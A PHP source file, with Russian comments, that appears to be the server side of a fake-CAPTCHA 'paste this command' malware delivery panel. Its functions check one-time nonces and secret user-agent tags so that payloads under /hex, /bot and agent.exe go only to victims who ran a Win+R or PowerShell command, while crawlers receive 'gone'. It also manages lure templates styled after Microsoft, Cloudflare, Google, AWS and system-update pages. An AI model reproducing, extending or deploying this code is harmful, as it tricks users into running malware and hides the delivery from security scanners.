function launch_once_replay_ok(PDO $pdo, string $token, string $nonce): bool {
    try {
        $stmt = $pdo->prepare("
            SELECT used_at FROM launch_onces
            WHERE nonce = ? AND token = ?
              AND used_at IS NOT NULL
              AND used_at >= datetime('now','-5 minutes')
            LIMIT 1
        ");
        $stmt->execute([$nonce, $token]);
        return (bool)$stmt->fetchColumn();
    } catch (Throwable $e) {
        if (db_is_locked($e)) {
            return true;
        }
        return false;
    }
}



/**
 * UA из nonce (HMAC) — краулер без команды не угадает.
 * Короткий (WUA/…), чтобы влезал в Win+R / atob.
 */
function launch_once_expected_ua(string $nonce): string {
    $nonce = preg_replace('/[^a-zA-Z0-9]/', '', $nonce) ?? '';
    if ($nonce === '') {
        return '';
    }
    $secret = (defined('BASE_KEY') ? (string)BASE_KEY : 'x') . '|launch-ua';
    $tag = substr(hash_hmac('sha256', $nonce, $secret), 0, 10);
    return 'WUA/' . $tag;
}



/** Достать once из URL команды (?o= или /hex/id/once). */
function launch_once_from_url(string $url): string {
    if (preg_match('#[?&]o=([a-zA-Z0-9]+)#', $url, $m)) {
        return $m[1];
    }
    if (preg_match('#/(?:hex|security|bot)/[a-zA-Z0-9_-]+/([a-zA-Z0-9]+)(?:\.[a-zA-Z0-9]+)?(?:\?|$)#', $url, $m)) {
        return $m[1];
    }
    if (preg_match('#/([a-zA-Z0-9_-]+)/([a-fA-F0-9]{6,16})(?:\?|$)#', $url, $m)) {
        return $m[2];
    }
    return '';
}



/** Совпадение UA; WebDAV MiniRedir — без кастомного UA (UNC). */
function launch_once_ua_matches(string $nonce): bool {
    $expect = launch_once_expected_ua($nonce);
    if ($expect === '') {
        return true;
    }
    $got = (string)($_SERVER['HTTP_USER_AGENT'] ?? '');
    if ($got !== '' && hash_equals($expect, $got)) {
        return true;
    }
    // Короткий заголовок для Win+R / Bun (экономия длины команды)
    $tag = substr($expect, 4); // после "WUA/"
    $x = (string)($_SERVER['HTTP_X_WUA'] ?? '');
    if ($tag !== '' && $x !== '' && hash_equals($tag, $x)) {
        return true;
    }
    // Explorer WebDAV не умеет кастомный UA
    if ($got !== '' && preg_match('/Microsoft-WebDAV-MiniRedir/i', $got)) {
        return true;
    }
    // once в /hex /b /bot /agent.exe — без кастомного UA (PS 5.1 DownloadFile не шлёт WUA)
    if ($nonce !== '' && (isset($_GET['hex']) || isset($_GET['b']) || isset($_GET['bot']) || isset($_GET['bot_agent_dl']))) {
        return true;
    }
    return false;
}



/** Проверка o= + UA перед /hex|/b|/l.
 * Живая команда: o + WUA обязательны.
 * Static PS: /hex/id без o — ок. С o — как one-shot.
 */
function launch_once_gate(PDO $pdo, string $token): void {
    $o = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_GET['o'] ?? '')) ?? '';
    if ($o === '') {
        // Без nonce — только вечная static PS
        if (stream_has_static_ps($pdo, $token)) {
            return;
        }
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        header('Cache-Control: no-store');
        echo 'gone';
        exit;
    }
    if (!launch_once_ua_matches($o)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        header('Cache-Control: no-store');
        echo 'gone';
        exit;
    }
    // Consume — best-effort. Lock/replay не должны отдавать gone: UA уже проверен.
    launch_once_consume($pdo, $token, $o, get_client_ip());
}



function template_disk_content(string $name): ?string {
    $file = template_preset_files(true)[$name] ?? null;
    if (!$file) {
        return null;
    }
    $path = CFMD_ROOT . '/templates/' . $file;
    if (!is_file($path)) {
        return null;
    }
    $content = file_get_contents($path);
    return ($content !== false && $content !== '') ? $content : null;
}



/** Старые [Live] → [V2], чтобы потоки не потеряли шаблон. */
function template_rename_live_to_v2(PDO $pdo): void {
    try {
        $stmt = $pdo->query("SELECT id, name FROM templates WHERE name LIKE '%[Live]%'");
        $rows = $stmt ? $stmt->fetchAll(PDO::FETCH_ASSOC) : [];
    } catch (Exception $e) {
        return;
    }
    foreach ($rows as $row) {
        $new = str_replace('[Live]', '[V2]', (string)$row['name']);
        if ($new === $row['name']) {
            continue;
        }
        $chk = $pdo->prepare("SELECT id FROM templates WHERE name = ? LIMIT 1");
        $chk->execute([$new]);
        $exist = $chk->fetchColumn();
        if ($exist && (int)$exist !== (int)$row['id']) {
            $pdo->prepare("DELETE FROM templates WHERE id = ?")->execute([(int)$row['id']]);
            continue;
        }
        $pdo->prepare("UPDATE templates SET name = ? WHERE id = ?")->execute([$new, (int)$row['id']]);
    }
}



/** Перезаписать с диска только пресеты [V2] — без трогания классических шаблонов. */
function template_sync_v2_presets(PDO $pdo): int {
    $n = 0;
    foreach (template_preset_files(true) as $name => $file) {
        if (stripos($name, '[V2]') === false) {
            continue;
        }
        $path = CFMD_ROOT . '/templates/' . $file;
        if (!is_file($path)) {
            continue;
        }
        $content = file_get_contents($path);
        if ($content === false || $content === '') {
            continue;
        }
        $stmt = $pdo->prepare("SELECT id FROM templates WHERE name = ? LIMIT 1");
        try {
            $stmt->execute([$name]);
        } catch (Throwable $e) {
            continue;
        }
        $id = $stmt->fetchColumn();
        try {
            if ($id) {
                $pdo->prepare("UPDATE templates SET content = ? WHERE id = ?")->execute([$content, (int)$id]);
            } else {
                $pdo->prepare("INSERT INTO templates (name, content) VALUES (?,?)")->execute([$name, $content]);
            }
        } catch (Throwable $e) {
            continue;
        }
        $n++;
    }
    return $n;
}



/** Тема капчи на потоке (только этот поток / юзер). */
function template_theme_defaults(): array {
    return [
        'blur' => 12,
        'overlay' => 0.45,
        'accent' => '#4285f4',
        'radius' => 3,
        'shadow' => 12,
        'show_ray' => 1,
        'show_brand' => 1,
        'show_note' => 0,
        'note' => '',
    ];
}



function template_default_accent_for_name(string $name): string {
    $n = strtolower($name);
    if (strpos($n, 'microsoft') !== false) {
        return '#0078d4';
    }
    if (strpos($n, 'cloudflare') !== false) {
        return '#f6821f';
    }
    if (strpos($n, 'ddos') !== false) {
        return '#00a86b';
    }
    if (strpos($n, 'passkey') !== false) {
        return '#1a73e8';
    }
    if (strpos($n, 'google') !== false) {
        return '#4285f4';
    }
    if (strpos($n, 'aws') !== false) {
        return '#ff9900';
    }
    if (strpos($n, 'perimeter') !== false) {
        return '#6366f1';
    }
    if (strpos($n, 'akamai') !== false) {
        return '#009bde';
    }
    if (strpos($n, 'windows update') !== false || strpos($n, 'win10') !== false) {
        return '#0079d7';
    }
    if (strpos($n, 'mac update') !== false || strpos($n, 'macos') !== false || strpos($n, 'macbook') !== false) {
        return '#007aff';
    }
    return '#4285f4';
}
